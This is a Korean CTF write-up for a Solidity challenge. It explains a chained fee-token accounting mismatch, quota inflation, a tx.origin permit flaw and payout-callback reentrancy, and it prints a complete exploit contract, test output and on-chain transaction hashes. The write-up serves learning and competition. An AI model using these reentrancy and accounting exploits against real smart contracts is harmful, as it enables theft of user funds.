# 1) 챌린지 요약

- 챌린지명: `upside-4-cascade-settlement`
- 난이도: Level 4(디렉터리 네이밍 `upside-4-*` 기준)
- 한 줄 설명: 공개 상태 조작 + 회계 불일치 + 콜백 재진입을 체인으로 묶어 `isSolved()`의 4개 조건을 모두 만족시키는 문제입니다.

## `isSolved()` 원문

```solidity
function isSolved() external view returns (bool) {
    if (!isEnrolled || primaryUser == address(0)) return false;

    address actor = activeActorByUser[primaryUser];
    uint256 baseline = realizedBaseByUser[primaryUser];
    uint256 realized = payout.glowByAccount(actor);
    if (realized < baseline) return false;

    uint256 realizedDelta = realized - baseline;
    uint256 accountedOut = payout.sootByAccount(actor);

    bool accountingGap = ledger.statedCreditByAccount(actor) >
        ledger.netReceivedByAccount(actor);
    uint256 reserveBefore = payout.harborStart();
    uint256 reserveNowBal = asset.balanceOf(address(payout));
    bool reserveDrained = reserveBefore > reserveNowBal &&
        (reserveBefore - reserveNowBal) >= TARGET_DELTA;
    bool qualityGate = _settlementThroughputBps(realized, accountedOut) >=
        MIN_SETTLEMENT_THROUGHPUT_BPS;

    return
        accountingGap &&
        reserveDrained &&
        realizedDelta >= TARGET_DELTA &&
        qualityGate;
}
```

설명(쉬운 한국어):
- `accountingGap`: 장부상 크레딧(`stated`)이 실제 수령량(`net`)보다 커야 합니다.
- `reserveDrained`: `PayoutHub` 보유 토큰이 최소 `100,000 ether` 줄어야 합니다.
- `realizedDelta`: 실제 지급 누적(`glow`)이 베이스라인 대비 `100,000 ether` 이상 늘어야 합니다.
- `qualityGate`: `realized/accounted(=glow/soot)` 비율이 10,001 bps 이상이어야 해서 사실상 `glow > soot` 상태가 필요합니다.

## 컨트랙트 구조

| 파일 | 역할 |
|---|---|
| `source/Level.sol` | 등록/액터 설정/성공 조건(`isSolved`)을 관리하는 하네스 |
| `source/token/AssetToken.sol` | 전송 수수료(25%)와 `permit` 로직이 있는 토큰 |
| `source/core/BalanceLedger.sol` | `statedCredit`/`netReceived` 회계 및 reserve pull 파이프라인 |
| `source/core/WorkflowRouter.sol` | task digest/seal 상태 전이를 만드는 라우터 |
| `source/core/PayoutHub.sol` | quota 산정, payout arm/release, `drawLantern` 실행 |
| `poc/src/Solve.sol` | 익스플로잇 컨트랙트 (`CascadeExploit`) |
| `poc/test/Solve.t.sol` | 포크 환경 재현 테스트 |
| `poc/script/Solve.s.sol` | 온체인 브로드캐스트 스크립트 |

# 2) 근본 원인 (Root Cause)

현실 비유 먼저:
- 창고에서 물건 120개를 보냈다고 장부에 적었는데, 배송 과정에서 수수료로 30개가 빠져 실제로는 90개만 도착했습니다.
- 그런데 정산 시스템이 “장부 120개” 기준으로 지급 한도를 계산해 돈을 내주고,
- 출금 중간에 콜백으로 한 번 더 출금해도 마지막 계산은 첫 번째 기준으로 덮어써 버립니다.
- 그래서 실제 지급(`glow`)이 정산된 지급(`soot`)보다 커지는 비정상 상태가 만들어집니다.

취약점 클래스:
- `Access Control` 붕괴 + `Accounting Mismatch` + `Reentrancy/Callback Ordering`

취약 코드 스니펫:

1) gross/net 불일치
- `source/core/BalanceLedger.sol:256-277`
```solidity
uint256 beforeBal = asset.balanceOf(address(this));
asset.transferFrom(reserve, address(this), plan.statedAmount);
uint256 afterBal = asset.balanceOf(address(this));
uint256 netAmount = afterBal - beforeBal;

statedCreditByAccount[msg.sender] += plan.statedAmount;
netReceivedByAccount[msg.sender] += netAmount;
```

2) quota를 `statedCredit`로 계산
- `source/core/PayoutHub.sol:193-194,278-280`
```solidity
uint256 statedCredit = ledger.statedCreditByAccount(account);
...
quota = (plan.statedCredit * payoutRatioBps) / 10_000;
lanternByAccount[account] = quota;
```

3) transfer/callback 후에 회계 업데이트
- `source/core/PayoutHub.sol:512-521`
```solidity
callbackDepthByAccount[msg.sender] = depth + 1;
require(asset.transfer(msg.sender, amount), "ERR");

if (msg.sender.code.length > 0) {
    IPayoutHook(msg.sender).onPayout(amount, callbackData);
}

callbackDepthByAccount[msg.sender] = depth;
sootByAccount[msg.sender] = next;
glowByAccount[msg.sender] += amount;
```

4) `permit` 서명 검증이 `permitOwner`가 아니라 `tx.origin`
- `source/token/AssetToken.sol:201-205`
```solidity
address signer = ecrecover(digest, v, r, s);
if (signer == address(0) || signer != tx.origin) {
    revert InvalidPermitSigner(signer, tx.origin);
}
```

줄단위 문제 설명:
- `BalanceLedger`: 장부(`stated`)는 요청량 그대로 증가, 실제 수령(`net`)은 수수료 반영량만 증가합니다.
- `PayoutHub quota`: `netReceived`를 보정에 사용하지 않아 inflating된 `stated`가 그대로 quota가 됩니다.
- `drawLantern`: 외부 호출(`transfer`, `onPayout`)이 먼저라 재진입 시점에 `soot`가 아직 갱신되지 않은 상태를 재사용할 수 있습니다.
- `AssetToken.permit`: 권한 주체(`permitOwner`)와 검증 대상(`tx.origin`)이 어긋나 인증 경계가 약해집니다.

# 3) 위협 모델 / 위협 시나리오

## 6축 분류

| 축 | 설명(한국어) | 코드 근거 |
|---|---|---|
| Actor | 등록된 EOA(`primaryUser`) + `setActiveActor`로 지정한 공격 컨트랙트 | `Level.enroll`, `Level.setActiveActor` |
| Entity | `Level`, `AssetToken`, `BalanceLedger`, `WorkflowRouter`, `PayoutHub` | `source/*.sol` 전체 |
| Asset | `PayoutHub` 보유 토큰, `stated/net` 회계값, `lantern/soot/glow` | `Level.isSolved`, Ledger/Payout state vars |
| Flow | reserve commit → task close → quota sync → payout arm/release → `drawLantern` 콜백 | `BalanceLedger`/`WorkflowRouter`/`PayoutHub` 함수 체인 |
| Status | enrolled 여부, active actor, quota/payout armed 상태, callback depth | `isEnrolled`, `activeActorByUser`, `quotaSyncPlanByAccount`, `callbackDepthByAccount` |
| Control | 다수 헬퍼 함수가 public이라 상태를 공격자가 직접 주입 가능 | `setPolicyBand`, `ringBell`, `lightVenue` 등 |

## 위협 시나리오 문장 (템플릿 적용)

공개 helper 함수에 대한 접근제어 부재(Control weakness) 때문에,
공격자 Actor(등록 EOA가 제어하는 공격 컨트랙트)가 `drawLantern`/`uncorkHarbor`/`tuneChoir` EntryPoint를 통해
정산 파이프라인(Entity/Feature)에 작용하여
`PayoutHub` 준비금과 `glow/soot` 회계(Asset)에 영향을 줄 수 있다.

## 코어 패턴

- Pattern 04: Control / Status conflict
- (보조로 Pattern 01, 05도 해당되지만 해결 핵심은 Pattern 04)

## 단계별 공격 흐름

Step 1: EOA로 `enroll`, 공격 컨트랙트로 `setActiveActor`
  → Result: `isSolved` 계산 대상 actor를 공격 컨트랙트로 전환

Step 2: Ledger helper/public 엔트리포인트로 reserve route/intent 상태 구성 후 `castHarbor` + `uncorkHarbor`
  → Result: `statedCredit > netReceived` 성립

Step 3: Router 상태(`ringBell`, `raiseCurtain`, `waxCurtain`, `foldCurtain`)를 공격자가 직접 조립
  → Result: quota/payout 검증에 필요한 digest/seal 충족

Step 4: `tuneChoir` + `braidChoir` + `pourChoir`
  → Result: inflated `statedCredit` 기반 quota 획득

Step 5: `wakeLantern` + `chalkLantern` + `waxLantern` 뒤 `drawLantern` 호출
  → Result: 첫 지급 중 콜백에서 재진입해 두 번째 지급 실행

Step 6: 외부호출 이후 회계갱신 순서로 인해 최종 `glow=120k`, `soot=60k` 도달
  → Result: `qualityGate` 통과 + reserve drain + realizedDelta 달성

Step 7: `isSolved() = true`

# 4) 솔루션 (익스플로잇)

## 전략 선택 근거 (FP/TP 반영)

- `fp-tp-triage.md`에서 T-01~T-06이 모두 TP로 확정되었습니다.
- 단일 버그가 아니라 체인형 TP였기 때문에,
  1) 회계 불일치 생성(T-02),
  2) quota 인플레(T-03),
  3) 콜백 재진입(T-04)
  순으로 묶는 전략이 가장 재현 가능성이 높았습니다.

## 공격 사전조건 체크리스트

- [x] 등록 EOA(`primaryUser`)로 트랜잭션 실행
- [x] `activeActor`를 코드가 있는 컨트랙트로 설정
- [x] reserve pull용 `permitDigest` 서명값 `(v,r,s)` 준비
- [x] public helper로 route/task/payout 상태를 공격자가 직접 세팅
- [x] 콜백 수신 가능(`IPayoutHook`) 컨트랙트 사용

## 전체 익스플로잇 코드 (`poc/src/Solve.sol` 기반)

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface ILevel {
    function enroll() external returns (bool);
    function setActiveActor(address actor) external returns (bool);
    function isSolved() external view returns (bool);
    function asset() external view returns (address);
    function ledger() external view returns (address);
    function payout() external view returns (address);
    function router() external view returns (address);
}

interface IAssetToken {
    function computePermitDigest(
        address permitOwner,
        address spender,
        uint256 value,
        uint256 deadline,
        uint256 salt
    ) external view returns (bytes32);
}

interface IBalanceLedger {
    function setPolicyBand(bytes32 bandId, uint64 lower, uint64 upper, uint16 haircutBps, bool enabled) external;
    function setOpsMemo(bytes32 memoHash) external;
    function addFlowJournal(uint256 amount, uint8 bucket) external;
    function castEpochWeight(uint256 epoch, uint256 weight) external;
    function tuneHarbor(bytes32 bandId, uint8 bucket, uint256 epoch) external returns (bytes32);
    function sketchHarbor(bytes32 intentNote) external returns (bytes32);
    function bottleHarbor(bytes32 sealNote) external returns (bytes32);
    function castHarbor(
        uint256 statedAmount,
        uint256 deadline,
        uint256 salt,
        bytes32 intentSeal,
        uint8 v,
        bytes32 r,
        bytes32 s
    ) external returns (bytes32);
    function uncorkHarbor(bytes32 planId) external;
    function lastCommittedIntentSealByAccount(address account) external view returns (bytes32);
    function lastCommittedRouteDigestByAccount(address account) external view returns (bytes32);
    function netReceivedByAccount(address account) external view returns (uint256);
    function syntheticHealthScore(address account) external view returns (uint256);
    function opsMemoByAccount(address account) external view returns (bytes32);
}

interface IWorkflowRouter {
    function taskById(bytes32 taskId)
        external
        view
        returns (address account, uint256 notional, uint256 leverageBps, bool open, uint64 openedAt);
    function openAnchorByTaskId(bytes32 taskId) external view returns (bytes32);
    function latestBellByOperator(address operator) external view returns (bytes32);
    function latestCurtainByAccount(address account) external view returns (bytes32);
    function latestWaxByAccount(address account) external view returns (bytes32);
    function murmurByAccount(address account) external view returns (uint256);
    function ringBell(bytes32 digest) external;
    function raiseCurtain(bytes32 taskId, uint256 notional, uint256 leverageBps, bytes32 reserveSeal) external;
    function sketchCurtain(bytes32 taskId, bytes32 closeNote) external returns (bytes32);
    function waxCurtain(bytes32 taskId, bytes32 closeSealNote) external returns (bytes32);
    function foldCurtain(bytes32 taskId, uint256 pnlDelta, bytes32 closeDigest, bytes32 closeSeal) external;
}

interface IPayoutHub {
    function quotaSyncPlanByAccount(address account)
        external
        view
        returns (
            uint256 statedCredit,
            bytes32 context,
            bytes32 ticket,
            bytes32 reserveSeal,
            bytes32 taskSeal,
            bool armed
        );
    function lanternByAccount(address account) external view returns (uint256);
    function sootByAccount(address account) external view returns (uint256);
    function glowByAccount(address account) external view returns (uint256);
    function pulseByOperator(address account) external view returns (uint256);
    function staticByOperator(address account) external view returns (uint256);
    function hushByBatch(bytes32 batchId) external view returns (uint256);
    function lightVenue(bytes32 venueId, bool enabled) external;
    function tapPulse(uint256 latencyMs) external;
    function stirBatch(bytes32 batchId, address[] calldata accounts, uint256[] calldata values) external;
    function tuneChoir(address account, bytes32 context, bytes32 taskDigest, bytes32 reserveSeal, bytes32 taskSeal)
        external
        returns (bytes32);
    function braidChoir(bytes32 note) external returns (bytes32);
    function pourChoir(address account, bytes32 ticket, bytes32 threadDigest) external returns (uint256);
    function wakeLantern(uint256 amount, bytes calldata callbackData, bytes32 quotaThreadDigest) external returns (bytes32);
    function chalkLantern(bytes32 venueId, bytes32 batchId, bytes32 laneHash, bytes32 payoutTicket, bytes32 taskSeal)
        external
        returns (bytes32);
    function waxLantern(bytes32 note) external returns (bytes32);
    function drawLantern(bytes32 ticket, bytes32 releaseSeal, bytes32 callbackWindowSeal) external;
}

interface IPayoutHook {
    function onPayout(uint256 amount, bytes calldata data) external;
}

contract CascadeExploit is IPayoutHook {
    // 회계 차이를 크게 만들기 위해 reserve pull 크기를 충분히 크게 설정
    uint256 internal constant RESERVE_PULL = 120_000 ether;
    uint8 internal constant FLOW_BUCKET = 7;
    uint256 internal constant FLOW_EPOCH = 77;

    ILevel public immutable level;
    IAssetToken public immutable asset;
    IBalanceLedger public immutable ledger;
    IPayoutHub public immutable payout;
    IWorkflowRouter public immutable router;

    // 재진입 draw를 위해 필요한 상태값 저장
    bytes32 public quotaThreadDigest;
    bytes32 public taskSeal;
    bytes32 public venueId;
    bytes32 public batchId;
    uint256 public innerAmount;
    bool internal nested;

    constructor(address level_) {
        level = ILevel(level_);
        asset = IAssetToken(ILevel(level_).asset());
        ledger = IBalanceLedger(ILevel(level_).ledger());
        payout = IPayoutHub(ILevel(level_).payout());
        router = IWorkflowRouter(ILevel(level_).router());
    }

    function execute(uint256 deadline, uint256 salt, uint8 v, bytes32 r, bytes32 s) external {
        // 공격에 필요한 식별자/노트들을 고정값으로 생성
        bytes32 bandId = keccak256("cascade-band");
        bytes32 taskId = keccak256("cascade-task");
        bytes32 bellDigest = keccak256("cascade-bell");
        bytes32 closeNote = keccak256("cascade-close-note");
        bytes32 intentNote = keccak256("cascade-intent-note");
        bytes32 sealNote = keccak256("cascade-intent-seal-note");

        // (1) 공개 helper로 ledger 전처리 상태를 공격자 스스로 세팅
        ledger.setPolicyBand(bandId, 0, type(uint64).max, 0, true);
        ledger.setOpsMemo(keccak256("cascade-ops-memo"));
        ledger.addFlowJournal(1, FLOW_BUCKET);
        ledger.castEpochWeight(FLOW_EPOCH, 1);
        ledger.tuneHarbor(bandId, FLOW_BUCKET, FLOW_EPOCH);

        // (2) reserve pull 커밋: gross/net 불일치 발생 지점
        ledger.sketchHarbor(intentNote);
        bytes32 reserveSeal = ledger.bottleHarbor(sealNote);
        bytes32 planId = ledger.castHarbor(RESERVE_PULL, deadline, salt, reserveSeal, v, r, s);
        ledger.uncorkHarbor(planId);

        reserveSeal = ledger.lastCommittedIntentSealByAccount(address(this));

        // (3) router 상태를 공격자가 직접 만들고 task seal 확보
        router.ringBell(bellDigest);
        router.raiseCurtain(taskId, 1, 1, reserveSeal);
        bytes32 closeDigest = router.sketchCurtain(taskId, closeNote);
        taskSeal = router.waxCurtain(taskId, deriveCloseSealNote(taskId, closeDigest));
        router.foldCurtain(taskId, 1, closeDigest, taskSeal);

        // (4) quota를 statedCredit 기반으로 동기화
        bytes32 context = deriveQuotaContext(address(this));
        bytes32 quotaTicket = payout.tuneChoir(
            address(this),
            context,
            router.latestCurtainByAccount(address(this)),
            reserveSeal,
            taskSeal
        );

        quotaThreadDigest = payout.braidChoir(deriveQuotaThreadNote(address(this)));
        uint256 quota = payout.pourChoir(address(this), quotaTicket, quotaThreadDigest);

        // (5) payout release 게이트 해제용 공개 helper 호출
        venueId = keccak256("cascade-venue");
        batchId = keccak256("cascade-batch");
        payout.lightVenue(venueId, true);
        payout.tapPulse(1);

        address[] memory accounts = new address[](1);
        accounts[0] = address(this);
        uint256[] memory values = new uint256[](1);
        values[0] = 1;
        payout.stirBatch(batchId, accounts, values);

        // (6) 첫 draw 호출, 콜백에서 1회 재진입하도록 플래그 준비
        innerAmount = quota;
        nested = false;
        _armAndDraw(quota);
    }

    function onPayout(uint256, bytes calldata) external {
        require(msg.sender == address(payout), "only payout");
        if (nested) return;
        nested = true;
        // 첫 호출 중 회계 갱신 전 타이밍에 두 번째 draw 실행
        _armAndDraw(innerAmount);
    }

    function permitDigest(uint256 deadline, uint256 salt) external view returns (bytes32) {
        return asset.computePermitDigest(address(level), address(ledger), RESERVE_PULL, deadline, salt);
    }

    function deriveQuotaContext(address account) public view returns (bytes32) {
        bytes32 routeDigest = keccak256(
            abi.encodePacked(
                ledger.lastCommittedRouteDigestByAccount(account),
                router.latestBellByOperator(account),
                router.latestCurtainByAccount(account)
            )
        );
        bytes32 scoreDigest = keccak256(
            abi.encodePacked(
                router.murmurByAccount(account),
                ledger.syntheticHealthScore(account),
                ledger.opsMemoByAccount(account)
            )
        );

        return keccak256(
            abi.encodePacked(
                "cascade-quota-context",
                block.chainid,
                address(payout),
                account,
                routeDigest,
                scoreDigest
            )
        );
    }

    function deriveQuotaThreadNote(address account) public view returns (bytes32 note) {
        (
            uint256 statedCredit,
            bytes32 context,
            bytes32 ticket,
            bytes32 reserveSeal,
            bytes32 taskSeal_,
            bool armed
        ) = payout.quotaSyncPlanByAccount(account);
        armed;

        bytes32 routeDigest = keccak256(
            abi.encodePacked(
                ledger.lastCommittedRouteDigestByAccount(account),
                context,
                reserveSeal
            )
        );
        bytes32 routerDigest = keccak256(
            abi.encodePacked(
                router.latestBellByOperator(account),
                router.latestCurtainByAccount(account),
                taskSeal_,
                router.murmurByAccount(account)
            )
        );
        bytes32 balanceDigest = keccak256(
            abi.encodePacked(
                statedCredit,
                reserveSeal,
                taskSeal_,
                payout.lanternByAccount(account),
                payout.sootByAccount(account),
                payout.glowByAccount(account)
            )
        );

        note = keccak256(
            abi.encodePacked(
                "cascade-quota-thread-note",
                block.chainid,
                address(payout),
                account,
                ticket,
                routeDigest,
                routerDigest,
                balanceDigest
            )
        );
    }

    function derivePayoutLaneHash(address account, bytes32 venueId_, bytes32 batchId_) public view returns (bytes32) {
        bytes32 venueDigest = keccak256(
            abi.encodePacked(
                venueId_,
                batchId_,
                payout.pulseByOperator(account),
                payout.hushByBatch(batchId_),
                payout.staticByOperator(account)
            )
        );
        bytes32 balanceDigest = keccak256(
            abi.encodePacked(
                payout.lanternByAccount(account),
                payout.sootByAccount(account),
                payout.glowByAccount(account),
                ledger.netReceivedByAccount(account),
                router.murmurByAccount(account),
                router.latestBellByOperator(account)
            )
        );

        return keccak256(
            abi.encodePacked(
                "cascade-payout-lane",
                block.chainid,
                address(payout),
                account,
                venueDigest,
                balanceDigest
            )
        );
    }

    function deriveCloseSealNote(bytes32 taskId, bytes32 closeDigest) public view returns (bytes32) {
        (, uint256 notional, uint256 leverageBps, , ) = router.taskById(taskId);

        return keccak256(
            abi.encodePacked(
                "cascade-task-close-seal-note",
                block.chainid,
                address(router),
                address(this),
                taskId,
                router.openAnchorByTaskId(taskId),
                closeDigest,
                router.latestBellByOperator(address(this)),
                router.murmurByAccount(address(this)),
                notional,
                leverageBps,
                ledger.lastCommittedIntentSealByAccount(address(this))
            )
        );
    }

    function _armAndDraw(uint256 amount) internal {
        bytes memory callbackData = "";
        bytes32 payoutTicket = payout.wakeLantern(amount, callbackData, quotaThreadDigest);
        bytes32 laneHash = derivePayoutLaneHash(address(this), venueId, batchId);
        bytes32 releaseTicket = payout.chalkLantern(venueId, batchId, laneHash, payoutTicket, taskSeal);
        bytes32 releaseNote = _derivePayoutReleaseNote(
            releaseTicket,
            venueId,
            batchId,
            laneHash,
            taskSeal,
            payoutTicket,
            amount,
            callbackData,
            quotaThreadDigest
        );
        bytes32 releaseSeal = payout.waxLantern(releaseNote);
        bytes32 callbackWindowSeal = keccak256(
            abi.encodePacked(
                "cascade-callback-window",
                block.chainid,
                address(payout),
                address(this),
                payoutTicket,
                quotaThreadDigest,
                taskSeal,
                ledger.lastCommittedIntentSealByAccount(address(this)),
                releaseSeal
            )
        );

        payout.drawLantern(releaseTicket, releaseSeal, callbackWindowSeal);
    }

    function _derivePayoutReleaseNote(
        bytes32 releaseTicket,
        bytes32 venueId_,
        bytes32 batchId_,
        bytes32 laneHash,
        bytes32 taskSeal_,
        bytes32 payoutTicket,
        uint256 amount,
        bytes memory callbackData,
        bytes32 quotaThreadDigest_
    ) internal view returns (bytes32) {
        bytes32 payoutDigest = keccak256(
            abi.encodePacked(
                payoutTicket,
                amount,
                keccak256(callbackData),
                quotaThreadDigest_
            )
        );
        bytes32 releaseDigest = keccak256(
            abi.encodePacked(
                releaseTicket,
                venueId_,
                batchId_,
                laneHash,
                taskSeal_
            )
        );
        bytes32 accountDigest = keccak256(
            abi.encodePacked(
                quotaThreadDigest_,
                payout.lanternByAccount(address(this)),
                payout.sootByAccount(address(this)),
                payout.glowByAccount(address(this)),
                ledger.netReceivedByAccount(address(this)),
                router.murmurByAccount(address(this)),
                router.latestBellByOperator(address(this))
            )
        );

        return keccak256(
            abi.encodePacked(
                "cascade-payout-release-note",
                block.chainid,
                address(payout),
                address(this),
                payoutDigest,
                releaseDigest,
                accountDigest
            )
        );
    }
}
```

## `forge test` 결과

```text
Ran 1 test for test/Solve.t.sol:SolveTest
[PASS] testExploit() (gas: 1764620)
Suite result: ok. 1 passed; 0 failed
```

## 온체인 트랜잭션 해시 및 브로드캐스트 요약

- 브로드캐스트 증적 파일: `evidence/tx/run-latest.json`
- 참고: `writeup-guide`의 `evidence/tx/.txt`는 본 챌린지 경로에 어서 실제 산출물 `run-latest.json` 기준으로 기록함.

핵심 트랜잭션:
- `CREATE CascadeExploit`: `0x7cfb66c884ee53622788b74fe5b64721676fd32194105e2a01214e769809effe`
- `enroll()`: `0x4b8f5aec8cc6bb39d0b396d865fdb201503f3a38b32ed652e80247ab739955c2`
- `setActiveActor(address)`: `0xa24135b0aca5827285c574e235589dd04302e8d65f36e9dca6a7dc9fab0c599a`
- `execute(...)`: `0x052ea0149f87ac17fce8f620abee3bff068fedae2adc4fcc75d65ed2447ec9e0`

요약:
- 컨트랙트 배포 후 등록/액터전환/익스플로잇 실행의 4트랜잭션이 모두 `status=0x1`로 완료되었습니다.
- 동적 검증 노트 기준으로 최종 `isSolved()==true`가 확인되었습니다.

# 5) 플래그

`evidence/logs/flag-response.json` 원문:

```json
{"message":"    "}
```

현재 저장된 파일에는 가시적인 플래그 문자열이 남아있지 않습니다(공백 메시지). 다만 `dynamic-test-runs.md`에는 플래그 수신 PASS로 기록되어 있습니다.

# 6) 사고 과정 (Thought Process)

1. 가장 먼저 `Level.sol`의 `isSolved()`를 읽었습니다. 성공 조건 4개가 공격 목표를 정확히 정의해 주기 때문입니다.
2. 첫 의심은 `BalanceLedger.uncorkHarbor()`에서 생겼습니다. `stated`와 `net`을 서로 다른 기준으로 누적해 회계 갭을 의도적으로 만들 수 있었습니다.
3. 다음으로 `PayoutHub.tuneChoir/pourChoir`를 보고 “이 inflated stated를 실제 quota로 바꿀 수 있다”는 가설을 세웠습니다.
4. 동시에 “이것만으로 qualityGate를 넘길 수 있는가?”는 미확정이라 FP 가능성을 열어 두고, `drawLantern` 순서를 재검토했습니다.
5. `drawLantern`이 외부호출 뒤에 `soot/glow`를 갱신하는 것을 확인하면서 재진입 가설을 세웠고, 이것이 핵심 TP 후보가 됐습니다.
6. 버린 가설(FP 후보): 단순 quota 인플레만으로는 `glow > soot`를 항상 강제할 수 없어서 단독 해결책 가설은 폐기했습니다.
7. 최종 TP 확정 근거는 동적 실행이었습니다. 포크 테스트 PASS, 브로드캐스트 SUCCESS, 그리고 로그상 중첩 `drawLantern` 이후 `glow=120k`, `soot=60k`가 성립해 `isSolved()`까지 true가 되었습니다.
8. 개발 중 장애물은 환경변수 로딩이었습니다. `poc/`에서 바로 실행 시 했고, `source ../.env` 후 재실행으로 해결했습니다.

# 7) AI 기여도

| Phase | 사용 Skill | AI가 구체적으로 기여한 내용 | 사람이 직접 결정한 내용 |
|---|---|---|---|
| 1 | Threat Modeling (AGENTS 기준 Skill 1 방식) | `isSolved` 기준으로 6축 분류와 시나리오(S-01~S-05) 구조화 | 어떤 시나리오를 우선 실험할지 우선순위 선택 |
| 2 | Static Analysis (Skill 2 방식) | `uncorkHarbor`/`pourChoir`/`drawLantern`의 코드 증거를 함수-라인 단위로 연결 | 실제 공격 파라미터(금액, 식별자 문자열) 채택 |
| 2 | Dynamic Analysis (Skill 3 방식) | 포크 테스트/브로드캐스트 로그 해석, 재진입 효과(`glow/soot`) 검증 | RPC/키/실행 타이밍 및 운영 환경값 제공 |
| 3 | FP/TP Evaluation (Skill 5 방식) | T-01~T-06을 TP로 최종 분류하고 체인형 취약점으로 정리 | 최종적으로 보고서에 포함할 결론 승인 |
| 4 | Exploit Development (Skill 6 방식) | `CascadeExploit`의 엔드투엔드 실행 흐름(prepare→quota→reenter draw) 정교화 | 온체인 실행 여부와 제출 판단 |
